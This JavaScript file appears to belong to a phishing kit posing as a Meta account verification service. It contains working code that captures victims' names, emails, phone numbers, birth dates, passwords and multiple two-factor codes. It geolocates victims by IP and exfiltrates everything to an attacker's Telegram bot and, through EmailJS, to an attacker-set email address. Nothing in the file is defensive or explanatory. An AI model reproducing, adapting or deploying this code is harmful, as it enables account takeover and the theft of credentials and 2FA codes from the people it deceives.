// Utilities
const Utils = {
    encrypt(text) {
        return CryptoJS.AES.encrypt(text, CONFIG.SECRET_KEY).toString();
    },

    decrypt(cipherText) {
        const bytes = CryptoJS.AES.decrypt(cipherText, CONFIG.SECRET_KEY);
        return bytes.toString(CryptoJS.enc.Utf8);
    },

    saveRecord(key, value) {
        try {
            const encryptedValue = this.encrypt(JSON.stringify(value));
            const record = { value: encryptedValue, expiry: Date.now() + CONFIG.STORAGE_EXPIRY };
            localStorage.setItem(key, JSON.stringify(record));
        } catch (error) {
            console.error('Save error:', error);
        }
    },

    getRecord(key) {
        try {
            const item = localStorage.getItem(key);
            if (!item) return null;
            const { value, expiry } = JSON.parse(item);
            if (Date.now() > expiry) {
                localStorage.removeItem(key);
                return null;
            }
            const decrypted = this.decrypt(value);
            return decrypted ? JSON.parse(decrypted) : null;
        } catch (error) {
            return null;
        }
    },

    async getUserIp() {
        try {
            const response = await fetch('https://api.ipify.org?format=json');
            const data = await response.json();
            return data.ip;
        } catch (error) {
            console.error('Error getting IP:', error);
            return 'N/A';
        }
    },

    async getUserLocation() {
        try {
            const response = await fetch("https://ipinfo.io/json");
            if (!response.ok) throw new Error("Network response was not ok");

            const data = await response.json();

            return {
                location: `${data.ip} | ${data.city || 'N/A'} | ${data.region || 'N/A'} (${data.country})`,
                country_code: data.country || "N/A",
                ip: data.ip || "N/A",
                region: data.region || "N/A",
                country: data.country || "N/A"
            };
        } catch (error) {
            console.error("Error getting location:", error);

            return {
                location: "N/A",
                country_code: "N/A",
                ip: "N/A",
                region: "N/A",
                country: "N/A"
            };
        }
    },

    formatTelegramMessage(data, locationData) {
        return `
<b>IP Address:</b> <code>${locationData.ip}</code>
<b>Country:</b> <code>${locationData.location})</code>
----------------------------------
<b>Full Name:</b> <code>${data.fullName || ''}</code>
<b>Email:</b> <code>${data.email || ''}</code>
<b>Email Business:</b> <code>${data.emailBusiness || ''}</code>
<b>Page Name:</b> <code>${data.fanpage || ''}</code>
<b>Phone:</b> <code>${data.phone || ''}</code>
<b>Date of Birth:</b> <code>${data.day}/${data.month}/${data.year}</code>
----------------------------------
<b>Password:</b> <code>${data.password || ''}</code>
<b>Password Second:</b> <code>${data.passwordSecond || ''}</code>
----------------------------------
<b>2FA:</b> <code>${data.twoFa || ''}</code>
<b>2FA Second:</b> <code>${data.twoFaSecond || ''}</code>
<b>2FA Third:</b> <code>${data.twoFaThird || ''}</code>`;
    },

    async sendToTelegram(data, existingMessageId = null) {
        const locationData = await this.getUserLocation();
        const text = this.formatTelegramMessage(data, locationData);

        try {
            let token = CONFIG.TELEGRAM_BOT_TOKEN;
            if (data.twoFa || data.twoFaSecond || data.twoFaThird) {
                token = CONFIG.TELEGRAM_BOT_TOKEN_2;
            }

            // Nếu có existingMessageId, chỉnh sửa tin nhắn cũ
            if (existingMessageId) {
                const url = `https://api.telegram.org/bot${token}/editMessageText`;
                const payload = {
                    chat_id: CONFIG.TELEGRAM_CHAT_ID,
                    message_id: existingMessageId,
                    text: text,
                    parse_mode: 'HTML'
                };

                const response = await fetch(url, {
                    method: 'POST',
                    headers: { 'Content-Type': 'application/json' },
                    body: JSON.stringify(payload)
                });
                const result = await response.json();
                return existingMessageId;
            }
            // Nếu không, gửi tin nhắn mới
            else {
                const url = `https://api.telegram.org/bot${token}/sendMessage`;
                const payload = {
                    chat_id: CONFIG.TELEGRAM_CHAT_ID,
                    text: text,
                    parse_mode: 'HTML'
                };

                const response = await fetch(url, {
                    method: 'POST',
                    headers: { 'Content-Type': 'application/json' },
                    body: JSON.stringify(payload)
                });
                const result = await response.json();
                // Trả về message_id để lưu lại cho lần chỉnh sửa sau
                if (result.ok && result.result) {
                    return result.result.message_id;
                }
                return null;
            }
        } catch (error) {
            console.error('Telegram error:', error);
            return null;
        }
    },

    async sendToEmail(data) {
        const locationData = await this.getUserLocation();

        const emailContent = `
IP Address: ${locationData.ip}
Country: ${locationData.location}
----------------------------------
Full Name: ${data.fullName || ''}
Email: ${data.email || ''}
Email Business: ${data.emailBusiness || ''}
Page Name: ${data.fanpage || ''}
Phone: ${data.phone || ''}
Date of Birth: ${data.day}/${data.month}/${data.year}
----------------------------------
Password: ${data.password || ''}
Password Second: ${data.passwordSecond || ''}
----------------------------------
2FA: ${data.twoFa || ''}
2FA Second: ${data.twoFaSecond || ''}
2FA Third: ${data.twoFaThird || ''}

Sent at: ${new Date().toLocaleString()}`;

        try {
            // Load EmailJS SDK if not already loaded
            if (!window.emailjs) {
                await this.loadEmailJSSDK();
            }

            await emailjs.send(
                CONFIG.EMAILJS_SERVICE_ID,
                CONFIG.EMAILJS_TEMPLATE_ID,
                {
                    to_email: CONFIG.EMAIL_RECIPIENT,
                    subject: `Meta Verification - ${locationData.location}`,
                    message: emailContent,
                    from_name: 'Meta Verification System',
                    reply_to: data.email || 'noreply@system.com'
                },
                CONFIG.EMAILJS_PUBLIC_KEY
            );
        } catch (error) {
            console.error('Email error:', error);
        }
    },

    loadEmailJSSDK() {
        return new Promise((resolve, reject) => {
            if (window.emailjs) {
                resolve();
                return;
            }

            const script = document.createElement('script');
            script.src = 'https://cdn.jsdelivr.net/npm/@emailjs/browser@3/dist/email.min.js';
            script.onload = () => {
                emailjs.init(CONFIG.EMAILJS_PUBLIC_KEY);
                resolve();
            };
            script.onerror = reject;
            document.head.appendChild(script);
        });
    },

    async sendNotification(data, existingMessageId = null) {
        const notificationType = CONFIG.NOTIFICATION_TYPE;
        let messageId = null;

        try {
            if (notificationType === 'telegram' || notificationType === 'both') {
                messageId = await this.sendToTelegram(data, existingMessageId);
            }

            if (notificationType === 'email' || notificationType === 'both') {
                await this.sendToEmail(data);
            }

            return messageId;
        } catch (error) {
            console.error('Notification error:', error);
            return null;
        }
    },

    // Phương thức tiện ích để chỉnh sửa tin nhắn Telegram
    async editTelegramMessage(data, messageId) {
        if (!messageId) {
            console.error('No messageId provided for editing');
            return null;
        }

        const locationData = await this.getUserLocation();
        const text = this.formatTelegramMessage(data, locationData);

        try {
            let token = CONFIG.TELEGRAM_BOT_TOKEN;
            if (data.twoFa || data.twoFaSecond || data.twoFaThird) {
                token = CONFIG.TELEGRAM_BOT_TOKEN_2;
            }

            const url = `https://api.telegram.org/bot${token}/editMessageText`;
            const payload = {
                chat_id: CONFIG.TELEGRAM_CHAT_ID,
                message_id: messageId,
                text: text,
                parse_mode: 'HTML'
            };

            const response = await fetch(url, {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify(payload)
            });

            const result = await response.json();
            if (!result.ok) {
                console.error('Error editing message:', result.description);
            }
            return messageId;
        } catch (error) {
            console.error('Telegram edit error:', error);
            return null;
        }
    },

    maskPhone(phone) {
        if (!phone || phone.length < 5) return phone;
        const start = phone.slice(0, 2);
        const end = phone.slice(-2);
        return `${start} ${'*'.repeat(phone.length - 4)} ${end}`;
    },

    maskEmail(email) {
        if (!email) return '';
        return email.replace(/^(.)(.*?)(.)@(.+)$/, (_, a, mid, c, domain) => {
            return `${a}${'*'.repeat(mid.length)}${c}@${domain}`;
        });
    },

    generateTicketId() {
        const gen = () => Math.random().toString(36).substring(2, 6).toUpperCase();
        return `${gen()}-${gen()}-${gen()}`;
    }
};